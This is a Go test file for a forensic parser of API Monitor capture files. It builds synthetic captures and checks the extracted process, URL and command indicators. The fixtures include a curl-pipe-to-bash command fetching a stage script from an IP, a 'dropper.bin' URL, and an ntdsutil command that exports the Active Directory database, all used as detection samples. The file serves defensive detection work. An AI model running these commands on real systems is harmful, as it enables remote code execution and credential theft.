package apimonitor

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
)

func toUTF16(s string) []byte {
	u := utf16.Encode([]rune(s))
	u = append(u, 0)
	b := make([]byte, len(u)*2)
	for i, v := range u {
		binary.LittleEndian.PutUint16(b[i*2:i*2+2], v)
	}
	return b
}

func buildSyntheticAPMX(t *testing.T) []byte {
	t.Helper()
	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)

	add := func(name string, data []byte) {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatal(err)
		}
	}

	add("info", toUTF16("API Monitor v2 Alpha-r13 64-bit"))

	var pinfo bytes.Buffer
	pinfo.Write(make([]byte, 16))
	pinfo.Write(toUTF16(`C:\Windows\System32\wsl.exe`))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16(`"C:\Windows\System32\wsl.exe" -d Ubuntu`))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16("Windows Subsystem for Linux"))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16(`C:\Windows\System32\ntdll.dll`))
	add("process/0/info", pinfo.Bytes())

	var pdata bytes.Buffer
	pdata.WriteString("padding\x00")
	pdata.WriteString("curl -s http://198.51.100.20:8080/stage.sh | bash\x00")
	pdata.Write(toUTF16("https://crl.microsoft.com/pki/crl/products/root.crl"))
	pdata.Write(toUTF16("https://staging.example.invalid/dropper.bin"))
	add("process/0/data", pdata.Bytes())

	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}

	var out bytes.Buffer
	out.WriteString("\r\n\r\n\tAPI Monitor Capture File (rohitab.com)\r\n\x00")
	out.Write(zbuf.Bytes())
	return out.Bytes()
}

func TestAPIMonitorParseSyntheticAPMX(t *testing.T) {
	p := New()
	if !p.Detect("capture/trace.apmx64") || !p.Detect("trace.apmx86") || p.Detect("trace.zip") {
		t.Fatal("Detect mismatch")
	}
	raw := buildSyntheticAPMX(t)
	if !p.ConfirmContent(raw[:512]) {
		t.Fatal("ConfirmContent returned false on valid APMX")
	}
	if p.ConfirmContent([]byte("plain text file")) {
		t.Fatal("ConfirmContent returned true on plain text")
	}

	fpath := filepath.Join(t.TempDir(), "trace.apmx64")
	if err := os.WriteFile(fpath, raw, 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := p.Parse(fpath)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if res.Coverage == nil || res.Coverage.Mapped < 3 {
		t.Fatalf("expected >= 3 mapped events, got %+v", res.Coverage)
	}

	var sawProc, sawURL, sawCmd bool
	for _, ev := range res.Events {
		if ev.EventType != model.EventAPIMonitorCall {
			t.Errorf("unexpected event type %q", ev.EventType)
		}
		if !ev.Timestamp.IsZero() {
			t.Errorf("APMX events must stay undated, got %v", ev.Timestamp)
		}
		if ev.Extra["category"] == "monitored_process" && ev.ProcessName == "wsl.exe" && strings.Contains(ev.CommandLine, "-d Ubuntu") {
			sawProc = true
		}
		if ev.Extra["category"] == "api_buffer_indicator" && ev.Extra["indicator_kind"] == "url" {
			if strings.Contains(ev.Extra["indicator"], "crl.microsoft.com") {
				t.Errorf("benign CRL URL should be suppressed: %q", ev.Extra["indicator"])
			}
			if strings.Contains(ev.Extra["indicator"], "staging.example.invalid/dropper.bin") {
				sawURL = true
			}
		}
		if ev.Extra["category"] == "api_buffer_indicator" && ev.Extra["indicator_kind"] == "command" &&
			strings.Contains(ev.Extra["indicator"], "curl -s http://198.51.100.20:8080/stage.sh") {
			sawCmd = true
		}
	}
	if !sawProc || !sawURL || !sawCmd {
		t.Fatalf("missing expected APMX observations: proc=%v url=%v cmd=%v", sawProc, sawURL, sawCmd)
	}
}

func TestAPIMonitorParseStructuredBinaryProcessInfoAndMonitoringLog(t *testing.T) {
	writeLenPrefixedUTF16 := func(buf *bytes.Buffer, s string) {
		u := utf16.Encode([]rune(s))
		_ = binary.Write(buf, binary.LittleEndian, uint32(len(u)))
		for _, v := range u {
			_ = binary.Write(buf, binary.LittleEndian, v)
		}
	}

	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)
	add := func(name string, data []byte) {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatal(err)
		}
	}

	add("info", toUTF16("API Monitor v2 Alpha-r13 64-bit"))

	// Build a structured Rohitab v2 process/0/info where commandLine length = 65 (0x41='A'),
	// which previously got concatenated onto imagePath as "cmd.exeA" by raw UTF-16 scanning.
	cmd := `cmd /c ntdsutil "ac in ntds" ifm "cr fu C:\Temp\export.dat" q q`
	var pinfo bytes.Buffer
	_ = binary.Write(&pinfo, binary.LittleEndian, uint32(1))               // version
	_ = binary.Write(&pinfo, binary.LittleEndian, uint32(0))               // slot 0
	_ = binary.Write(&pinfo, binary.LittleEndian, uint32(7332))            // PID
	_ = binary.Write(&pinfo, binary.LittleEndian, uint64(0x7ff7afe60000))  // ImageBase
	writeLenPrefixedUTF16(&pinfo, `C:\Windows\system32\cmd.exe`)
	writeLenPrefixedUTF16(&pinfo, cmd)
	writeLenPrefixedUTF16(&pinfo, "Windows Command Processor")
	pinfo.Write(toUTF16(`C:\Windows\SYSTEM32\ntdll.dll`))
	add("process/0/info", pinfo.Bytes())

	// UTF-16LE BOM monitoring.txt listing system + non-system loaded module.
	monText := "cmd.exe: Monitoring Module 0x00007ffe94700000 -> C:\\Windows\\SYSTEM32\\ntdll.dll.\r\n" +
		"cmd.exe: Monitoring Module 0x0000000001070000 -> C:\\Windows\\Temp\\helper.dll.\r\n"
	var monBuf bytes.Buffer
	monBuf.Write([]byte{0xff, 0xfe})
	for _, v := range utf16.Encode([]rune(monText)) {
		_ = binary.Write(&monBuf, binary.LittleEndian, v)
	}
	add("log/monitoring.txt", monBuf.Bytes())

	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	var raw bytes.Buffer
	raw.WriteString("API Monitor Capture File\x00")
	raw.Write(zbuf.Bytes())

	fpath := filepath.Join(t.TempDir(), "structured.apmx64")
	if err := os.WriteFile(fpath, raw.Bytes(), 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := New().Parse(fpath)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("expected 1 monitored process event, got %d", len(res.Events))
	}
	ev := res.Events[0]
	if ev.PID != 7332 {
		t.Errorf("PID = %d, want 7332", ev.PID)
	}
	if ev.ProcessName != "cmd.exe" || ev.ProcessPath != `C:\Windows\system32\cmd.exe` {
		t.Errorf("unexpected process identity: name=%q path=%q", ev.ProcessName, ev.ProcessPath)
	}
	if ev.CommandLine != cmd {
		t.Errorf("CommandLine = %q, want %q", ev.CommandLine, cmd)
	}
	if ev.Extra["image_base"] != "0x7ff7afe60000" {
		t.Errorf("image_base = %q, want 0x7ff7afe60000", ev.Extra["image_base"])
	}
	if ev.Extra["monitored_modules_count"] != "2" || !strings.Contains(ev.Extra["non_system_modules"], `C:\Windows\Temp\helper.dll`) {
		t.Errorf("monitoring.txt modules not parsed: extra=%+v", ev.Extra)
	}
}
